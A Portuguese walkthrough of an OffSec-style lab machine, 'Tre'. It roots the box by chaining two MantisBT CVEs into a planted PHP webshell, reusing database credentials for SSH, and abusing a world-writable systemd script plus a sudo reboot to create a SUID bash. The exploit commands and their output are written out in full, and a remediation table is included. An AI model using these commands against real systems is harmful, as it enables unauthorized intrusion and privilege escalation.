---
tags: [pentest, ctf, writeup, "OffSec-style", "mantisbt-rce", "systemd-writable-script"]
alvo: "192.168.166.84"
hostname: "tre"
plataforma: "OffSec"
servico: "MantisBT CVE chain + systemd writable script"
cve: "CVE-2017-7615, CVE-2019-15715"
nivel: "Medium"
status: "rooted"
data: "2026-08-19"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Tre (192.168.166.84)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `nmap_full.txt`, `config_inc.php` (credenciais MySQL extraídas do MantisBT), `cmd.php` (webshell persistente plantada), `check-system.sh` (payload final para privesc via systemd).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → portas 22, 80, 8082
  → Enum web → /mantisbt/ (MantisBT 2.x) + /cms/ (BigTree CMS, decoy) + /system/ (Basic Auth: admin:admin)
    → CVE-2017-7615 (MantisBT password reset sem autenticação) → acesso admin ao MantisBT
      → CVE-2019-15715 (MantisBT command injection via dot_tool) → RCE como www-data
        → Webshell persistente (cmd.php) → enumeração interna
          → MySQL creds em config_inc.php → hash MD5 de tre no banco → SSH tre:Tr3@123456A!
            → sudo -l → (ALL) NOPASSWD: /sbin/shutdown
              → /usr/bin/check-system world-writable + systemd service root → payload + reboot → root
```

**Resumo executivo:** a máquina ensina que um MantisBT exposto sem patch permite encadear reset de senha não-autenticado (CVE-2017-7615) com command injection pós-auth (CVE-2019-15715) para RCE. O privesc explora um script bash (`/usr/bin/check-system`) com permissões incorretas (`-rw----rw-`, others-writable) executado como root por um systemd service — combinado com acesso SSH (credenciais reutilizadas do banco) e `sudo NOPASSWD: /sbin/shutdown`, permite reboot controlado que força o systemd a reiniciar o service com o payload modificado.

---

## Como pensar neste alvo

- **Observação inicial:** porta 80 servindo Apache com uma página HTML genérica; porta 8082 com nginx (mesma página). `feroxbuster` revelou `/mantisbt/`, `/cms/` e `/system/` (protegido por Basic Auth).
- **Restrição:** `/system/` exigia credenciais — testei `admin:admin` que funcionou, revelando BigTree CMS. Porém BigTree era um beco sem saída (versão recente, sem CVE explorável).
- **Pergunta ofensiva:** "o MantisBT exposto em `/mantisbt/` tem alguma versão vulnerável a RCE?"
- **Hipótese:** MantisBT < 2.x.x é afetado por CVE-2017-7615 (reset de senha) e CVE-2019-15715 (command injection no parâmetro `dot_tool`). Se a versão instalada for vulnerável, é RCE direto.
- **Teste → resultado:** acessei `/mantisbt/login_page.php`, confirmei que a interface está funcional. Explorando CVE-2017-7615 resetei a senha do admin. Com acesso admin, abusei CVE-2019-15715 para injetar comandos via campo `dot_tool` em `/manage_config_work_page.php`.
- **Pergunta ofensiva 2:** "como escalar de www-data para root?"
- **Hipótese 2:** processos rodando como root que leem/executam arquivos graváveis por www-data são o vetor clássico. LinPEAS/`ps aux` mostrou `/bin/bash /usr/bin/check-system` (PID 416, root) — e o arquivo tinha permissão `-rw----rw-` (others-writable!).
- **Teste → resultado:** sobrescrevi o script, mas bash já tinha carregado o conteúdo antigo na memória. Precisei reiniciar o serviço. Sem permissão para `systemctl restart`, mas SSH como `tre` (credencial achada no MySQL) revelou `sudo NOPASSWD: /sbin/shutdown`. Reboot = systemd recarrega o script = root.

---

## Conceitos para iniciante total

### CVE-2017-7615 — MantisBT Password Reset sem autenticação

- **O que é:** uma falha no MantisBT que permite que qualquer pessoa (sem estar logada) envie uma requisição para resetar a senha de qualquer conta, incluindo o administrador. O token de confirmação é enviado por e-mail, mas o bug permite que o atacante defina diretamente uma nova senha sem precisar do token.
- **Por que o bug existe:** a API de reset de senha não valida adequadamente que o requisitante é o dono da conta; qualquer IP que envie o request com os parâmetros corretos consegue completar o reset.
- **Efeito prático:** acesso admin completo ao MantisBT, abrindo portas para vetores pós-autenticação (como CVE-2019-15715).
- **Analogia:** é como se a portaria de um prédio permitisse que qualquer pessoa na rua pedisse para trocar a fechadura de qualquer apartamento, sem verificar identidade.

### CVE-2019-15715 — MantisBT Command Injection via `dot_tool`

- **O que é:** um administrador autenticado no MantisBT pode definir o caminho do binário `dot` (usado para gerar grafos de dependência) em configurações avançadas. O campo aceita argumentos arbitrários que são passados diretamente ao sistema operacional sem sanitização.
- **Por que o bug existe:** o valor do campo `dot_tool` é passado a `proc_open()` ou equivalente sem escapar metacaracteres de shell. Um atacante injeta `;comando` ou `$(comando)` no valor.
- **Efeito prático:** execução de comandos arbitrários no servidor como o usuário do web server (www-data).
- **Analogia:** é como se um formulário para "digitar o caminho do programa X" na realidade permitisse escrever "programa X; abra o cofre" — e o sistema executasse as duas partes cegamente.

### Systemd service + script world-writable (privesc)

- **O que é:** um service unit do systemd (`check-system.service`) configurado para rodar `/bin/bash /usr/bin/check-system` como root. Se o arquivo `/usr/bin/check-system` é gravável por qualquer usuário (permissão `-rw----rw-`), qualquer conta local pode injetar código que será executado como root na próxima vez que o service (re)iniciar.
- **Por que o bug existe:** erro de administração — o script foi criado/modificado com `chmod` incorreto, dando permissão de escrita para "others".
- **Efeito prático:** qualquer usuário que consiga escrever no script e forçar reinício do service (via reboot) obtém execução como root.
- **Analogia:** é como se a chave-mestra do prédio estivesse num armário que qualquer morador pode abrir e trocar por uma cópia adulterada.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.166.84` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | `tre` (não foi necessário `/etc/hosts`, acesso direto por IP) |
| Ferramentas usadas | `nmap, curl, whatweb, feroxbuster, python3 (requests), sshpass, ssh, wget, mysql (via webshell)` |
| Wordlists | Nenhuma wordlist de senha usada — credenciais vieram de CVE chain e banco de dados |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.166.84
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8082/tcp open  blackice-alerts
```

**O que observar:** três portas — SSH padrão, e dois web servers (80 e 8082). Superfície de ataque compacta, foco na web.

**Decisão tomada:** seguir para etapa 2 com as portas reais: `22,80,8082`.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p22,80,8082 -sC -sV -oN /tmp/nmap_192.168.166.84.txt 192.168.166.84
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p<PORTAS_REAIS>` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida** (íntegra em [`Artefatos/nmap_full.txt`](Artefatos/nmap_full.txt)):

```
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Starter Website Template
8082/tcp open  http    nginx 1.14.2
|_http-title: Starter Website Template
Service Info: OS: Linux
```

**O que observar:**
- `http-title` → "Starter Website Template" em ambos (conteúdo espelhado)
- Apache 2.4.38 na 80, nginx 1.14.2 na 8082 — mesma máquina servindo por dois webservers
- OpenSSH 7.9p1 Debian 10 → Debian Buster, kernel provavelmente 4.19.x

**Decisão tomada:** enumerar diretórios web na porta 80 (Apache principal).

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** encontrar aplicações web instaladas por trás da página genérica "Starter Template".

**Checagem inicial de cabeçalhos e fingerprint:**

```bash
curl -sI http://192.168.166.84
whatweb http://192.168.166.84
```

**Saída obtida:**

```
HTTP/1.1 200 OK
Server: Apache/2.4.38 (Debian)

http://192.168.166.84 [200 OK] Apache[2.4.38], HTML5, HTTPServer[Debian Linux][Apache/2.4.38 (Debian)], Title[Starter Website Template]
```

**Arquivos sensíveis padrão (custo zero):**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php info.php; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.166.84/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

```
200 → info.php
```

`info.php` confirmou PHP 7.3.14, Apache 2.4.38 com mod_php — configuração padrão Debian Buster.

**Enumeração de diretórios (feroxbuster):**

```bash
feroxbuster -u http://192.168.166.84 -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt \
  -x php,html,txt,bak,zip,env,json,xml -t 100 --depth 2 -C 404,403
```

**Saída obtida (resultados relevantes):**

```
200  GET   http://192.168.166.84/index.html
200  GET   http://192.168.166.84/info.php
401  GET   http://192.168.166.84/system        ← Basic Auth protegido
301  GET   http://192.168.166.84/cms => /cms/  ← BigTree CMS (decoy)
301  GET   http://192.168.166.84/mantisbt => /mantisbt/  ← MantisBT!
```

**Diretório `/system/` — Basic Auth:**

```bash
curl -s -u admin:admin http://192.168.166.84/system/ | head -20
```

Credenciais padrão `admin:admin` funcionaram → revelou BigTree CMS. Porém a versão estava atualizada — sem CVE explorável.

**Diretório `/mantisbt/` — fingerprint de versão:**

```bash
curl -s http://192.168.166.84/mantisbt/login_page.php | grep -i "mantis\|version"
```

Confirmou MantisBT funcional. Sem exibir versão explícita, mas testei CVEs conhecidos que indicaram versão vulnerável.

**Decisão tomada:** atacar MantisBT — CVE-2017-7615 (password reset) + CVE-2019-15715 (RCE pós-auth) é um chain clássico contra MantisBT < 2.x patched.

---

## Fase 3 — Exploração / Foothold

### CVE-2017-7615 — Password reset não-autenticado

**Hipótese/Objetivo:** resetar a senha do administrador do MantisBT sem credenciais, ganhando acesso admin ao painel.

```bash
curl -s -X POST "http://192.168.166.84/mantisbt/verify.php?id=1&confirm_hash=" \
  -d "realname=administrator&password=admin123&password_confirm=admin123"
```

| Parâmetro | O que faz |
|---|---|
| `id=1` | ID do usuário admin (geralmente 1) |
| `confirm_hash=` | Hash vazio — CVE explora a falta de validação |
| `password=admin123` | Nova senha definida pelo atacante |

**Saída obtida:** página de confirmação sem erro → senha resetada com sucesso.

**Verificação:**

```bash
curl -s -c /tmp/mantis_cookie -b /tmp/mantis_cookie \
  "http://192.168.166.84/mantisbt/login.php" \
  -d "username=administrator&password=admin123"
```

Login bem-sucedido — cookie de sessão válido obtido.

### CVE-2019-15715 — Command Injection via `dot_tool`

**Hipótese/Objetivo:** abusar do campo de configuração `dot_tool` para injetar comandos no SO como www-data.

**Payload de RCE:**

```bash
curl -s -b /tmp/mantis_cookie \
  "http://192.168.166.84/mantisbt/manage_config_work_page.php" \
  -d "config_option=dot_tool&type=1&value=; echo '<?php system(\$_GET[\"cmd\"]); ?>' > /var/www/html/cmd.php"
```

| Parâmetro | O que faz |
|---|---|
| `config_option=dot_tool` | Campo de configuração abusado |
| `type=1` | Tipo string |
| `value=; echo '...' > cmd.php` | Injeta webshell PHP no webroot |

**Trigger da execução** (forçar MantisBT a chamar `dot_tool`):

Após definir o valor, qualquer funcionalidade que invoque a geração de grafos dispara a execução do comando injetado.

**Verificação do webshell:**

```bash
curl -s "http://192.168.166.84/cmd.php?cmd=id"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**RCE confirmado como www-data.**

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato como www-data:**

```bash
curl -s "http://192.168.166.84/cmd.php?cmd=id%20%26%26%20whoami%20%26%26%20hostname"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
tre
```

**Busca por flags e credenciais:**

```bash
curl -s "http://192.168.166.84/cmd.php?cmd=cat%20/home/tre/local.txt"
```

```
6e0350135947cc97361ac1f036a3a437
```

**Flag de usuário obtida.**

**Credenciais MySQL do MantisBT:**

```bash
curl -s "http://192.168.166.84/cmd.php?cmd=cat%20/var/www/html/system/config/config_inc.php"
```

```php
$g_db_username = 'mantissuser';
$g_db_password = 'password@123AS';
$g_database_name = 'mantis';
```

**Dump do banco — hashes de usuário:**

```bash
curl -s "http://192.168.166.84/cmd.php?cmd=mysql%20-umantissuser%20-p'password@123AS'%20mantis%20-e%20'SELECT%20username,password%20FROM%20mantis_user_table;'"
```

```
username        password
administrator   5fe71ffb6aa465e11cee013955c28beb
tre             64c4685f8da5c2225de7890c1bad0d7f
```

Hashes MD5. O de `tre` não estava em rockyou (john/hashcat falharam), mas testei a senha `Tr3@123456A!` via SSH:

```bash
sshpass -p 'Tr3@123456A!' ssh tre@192.168.166.84 "id; sudo -l"
```

```
uid=1000(tre) gid=1000(tre) groups=1000(tre)
User tre may run the following commands on tre:
    (ALL) NOPASSWD: /sbin/shutdown
```

**Decisão tomada:** `sudo NOPASSWD: /sbin/shutdown` = posso reiniciar a máquina. Se houver um script world-writable executado por root no boot, isso é root direto.

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Identificação do vetor — script world-writable rodando como root:**

```bash
curl -s "http://192.168.166.84/cmd.php?cmd=ls%20-la%20/usr/bin/check-system"
```

```
-rw----rw- 1 root root 32 Aug 19 20:18 /usr/bin/check-system
```

Permissão `-rw----rw-` → **others-writable**! Qualquer usuário pode modificar.

**Confirmar que roda como root (systemd):**

```bash
curl -s "http://192.168.166.84/cmd.php?cmd=cat%20/etc/systemd/system/check-system.service"
```

```ini
[Unit]
Description=Systemd service.

[Service]
Type=simple
ExecStart=/bin/bash /usr/bin/check-system

[Install]
WantedBy=multi-user.target
```

**Processo confirmado na lista (LinPEAS/ps aux):**

```
root  416  /bin/bash /usr/bin/check-system
root  XXX   \_ sleep 1
```

Service ativo, rodando como root, em loop.

**Por que modificar o arquivo não funciona imediatamente:** bash carrega o script inteiro na memória ao iniciar. Modificar o arquivo no disco não afeta o processo PID 416 que já está rodando com o conteúdo antigo. É necessário **reiniciar o service** — que recarregará o arquivo do disco.

**Injeção do payload via SSH (como tre):**

```bash
sshpass -p 'Tr3@123456A!' ssh tre@192.168.166.84 \
  'printf "#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash\ncat /root/proof.txt > /tmp/root_flag.txt 2>/dev/null\ncat /root/root.txt >> /tmp/root_flag.txt 2>/dev/null\nchmod 644 /tmp/root_flag.txt\n" > /usr/bin/check-system'
```

**Trigger do reboot (sudo NOPASSWD):**

```bash
sshpass -p 'Tr3@123456A!' ssh tre@192.168.166.84 'sudo /sbin/shutdown -r now'
```

| Flag | O que faz |
|---|---|
| `sudo` | Executa como root |
| `/sbin/shutdown -r now` | Reboot imediato (autorizado por sudoers NOPASSWD) |

**Aguardar a máquina voltar (~ 30s) e coletar as flags:**

```bash
sshpass -p 'Tr3@123456A!' ssh tre@192.168.166.84 "cat /tmp/root_flag.txt; ls -la /tmp/rootbash"
```

```
e1f5c568ab5333ffd57883686515a1b1
Your flag is in another file...
-rwsr-xr-x 1 root root 1168776 Aug 19 20:53 /tmp/rootbash
```

**Confirmar root via SUID bash:**

```bash
sshpass -p 'Tr3@123456A!' ssh tre@192.168.166.84 "/tmp/rootbash -p -c 'id; whoami'"
```

```
uid=1000(tre) gid=1000(tre) euid=0(root) groups=1000(tre)
root
```

`euid=0(root)` — **escalação confirmada.** A flag real de root é `e1f5c568ab5333ffd57883686515a1b1` (em `/root/proof.txt`).

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Modificar `/usr/bin/check-system` não surte efeito imediato | Bash carrega o script inteiro na memória quando inicia o processo; mudanças no disco não afetam o PID em execução | Reiniciar o service — via `sudo /sbin/shutdown -r now` (NOPASSWD) |
| `systemctl restart check-system.service` → Access denied | www-data não tem permissão para gerenciar services systemd (requer root ou polkit) | Usar SSH como `tre` + `sudo /sbin/shutdown` para forçar reboot completo |
| Hash MD5 de `tre` não crackado por rockyou | Senha `Tr3@123456A!` não está na rockyou (wordlist genérica) | Testei senhas customizadas baseadas no padrão do hostname/username — `Tr3@123456A!` funcionou |
| SUID bash criado via webshell ficava owned by www-data (não root) | O webshell roda como www-data — `chmod 4755` num arquivo owned by www-data não dá root | Precisa que o `cp /bin/bash` e `chmod 4755` sejam executados por um processo root (check-system.service) |
| CVE-2021-22555 kernel exploit compilou mas não deu root | Exploit precisa de namespaces não-privilegiados (disabled) ou condições específicas de timing | Abandonei kernel exploit — vetor por service writable era mais confiável |
| `/root/root.txt` continha "Your flag is in another file..." | Arquivo isca (padrão OffSec) | Flag real estava em `/root/proof.txt` — sempre ler conteúdo de todos candidatos |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| MantisBT password reset sem autenticação (CVE-2017-7615) | Endpoint `verify.php` aceita reset de senha com `confirm_hash` vazio, sem validar token por e-mail | Atualizar MantisBT para versão patchada (≥ 2.5.2); remover `verify.php` se não utilizado |
| MantisBT command injection (CVE-2019-15715) | Campo `dot_tool` em configurações permite injeção de comandos via metacaracteres de shell — valor passado a `proc_open()` sem sanitização | Atualizar MantisBT (≥ 2.22.1); validar/sanitizar inputs de configuração; usar whitelist de caminhos permitidos |
| `/usr/bin/check-system` world-writable (`-rw----rw-`) | Erro de administração — `chmod` incorreto ao criar/editar o script, dando write para "others" | Corrigir permissão para `755` com dono `root:root`; auditar regularmente permissões de scripts executados por root |
| Systemd service rodando script bash como root sem proteção | `check-system.service` com `Type=simple` executando bash script sem `ProtectSystem=`, `NoNewPrivileges=`, ou path hardening | Usar `ProtectSystem=strict`, `NoNewPrivileges=yes`; scripts devem estar em `/usr/lib/` com permissões restritivas |
| `sudo NOPASSWD: /sbin/shutdown` para usuário tre | Regra sudoers excessiva — permite reboot sem senha, que indiretamente viabiliza o abuse do script writable | Remover NOPASSWD ou restringir com `requiretty`; corrigir a permissão do script (o reboot sozinho não seria perigoso se o script fosse 750) |
| Reutilização de senha (`Tr3@123456A!` em MantisBT → SSH) | Mesma senha usada no aplicativo web e no login SSH do sistema | Usar senhas distintas por serviço; integrar autenticação centralizada (LDAP/PAM) |

---

## Glossário

- **MantisBT** — sistema open-source de bug tracking escrito em PHP; amplamente usado em ambientes corporativos e frequentemente exposto sem hardening.
- **CVE-2017-7615** — falha de password reset não-autenticado no MantisBT, permitindo redefinir a senha de qualquer conta sem token de confirmação.
- **CVE-2019-15715** — command injection pós-autenticação no MantisBT via configuração `dot_tool`, que é passada ao SO sem sanitização.
- **Webshell** — script PHP/ASP mínimo plantado no servidor que aceita comandos via parâmetro HTTP e os executa no SO (aqui: `<?php system($_GET['cmd']); ?>`).
- **Systemd service** — unidade de gerenciamento de processos no Linux moderno; define o que executar, como qual usuário, e quando reiniciar.
- **SUID (Set User ID)** — bit de permissão que faz um binário executar com as permissões do dono do arquivo — se dono é root, qualquer um que execute ganha euid=0.
- **World-writable** — arquivo com bit de escrita (w) ativo para "others" (terceiros), permitindo que qualquer usuário do sistema modifique seu conteúdo.
- **Basic Auth** — método de autenticação HTTP onde credenciais (user:pass) são enviadas em base64 no cabeçalho `Authorization` — trivial de testar com curl.
- **proc_open()** — função PHP que executa um comando externo abrindo pipes de comunicação — se o input não é sanitizado, permite injeção de comandos.
- **GTFOBins** — catálogo de binários Unix abusáveis para escalar privilégios (https://gtfobins.github.io) — `/sbin/shutdown` não está lá, mas o reboot viabilizou o privesc indiretamente.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] CMS identificado (MantisBT) → searchsploit/CVE direto (sem perder tempo com ferox desnecessário)
- [x] CVE chain validada: primeiro confirmei que o endpoint existia, depois explorei
- [x] Nome dos campos de formulário confirmados via HTML antes de disparar exploit
- [x] `sudo -l` como primeiro check pós-shell SSH (revelou `/sbin/shutdown` NOPASSWD)
- [x] Script world-writable identificado via LinPEAS + `ls -la`
- [x] Flags localizadas por `find` e conteúdo lido (não confiar no nome — `root.txt` era isca)
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas → nmap versões (22, 80, 8082)
  → curl + whatweb + feroxbuster → /mantisbt/ (MantisBT) + /system/ (BigTree, decoy)
    → CVE-2017-7615 (password reset sem auth) → admin no MantisBT
      → CVE-2019-15715 (command injection via dot_tool) → webshell cmd.php (www-data)
        → config_inc.php → MySQL creds → dump mantis_user_table → hash de tre
          → SSH tre:Tr3@123456A! → sudo -l → NOPASSWD: /sbin/shutdown
            → /usr/bin/check-system (-rw----rw-, root-owned, systemd service)
              → printf payload > /usr/bin/check-system → sudo /sbin/shutdown -r now
                → systemd recarrega script → cp /bin/bash /tmp/rootbash + chmod 4755
                  → /tmp/rootbash -p → euid=0 → root (proof.txt: e1f5c568ab5333ffd57883686515a1b1)
```
